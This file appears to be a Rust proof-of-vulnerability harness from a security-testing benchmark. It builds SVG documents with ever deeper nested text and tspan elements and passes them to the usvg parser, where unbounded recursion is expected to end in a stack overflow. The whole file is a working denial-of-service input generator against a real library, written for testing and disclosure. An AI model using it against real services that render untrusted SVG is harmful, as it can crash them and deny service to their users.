// PoV: usvg / text — nested `<text><tspan>…</tspan></text>`; text parse recurses, no depth check
// Amplifier: nested `<text><tspan>…</tspan></text>`; text parse recurses, no depth check
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-text        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    const HEAD: &str = "<svg xmlns=\"http://www.w3.org/2000/svg\">";
    const TAIL: &str = "</svg>";
    let mut s = String::with_capacity(HEAD.len() + TAIL.len() + 15 * n + 16);
    s.push_str(HEAD);
    s.push_str("<text>");
    for _ in 0..n {
        s.push_str("<tspan>");
    }
    s.push('x');
    for _ in 0..n {
        s.push_str("</tspan>");
    }
    s.push_str("</text>");
    s.push_str(TAIL);
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let text = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    match usvg::Tree::from_str(text, &usvg::Options::default()) {
        Ok(_tree) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
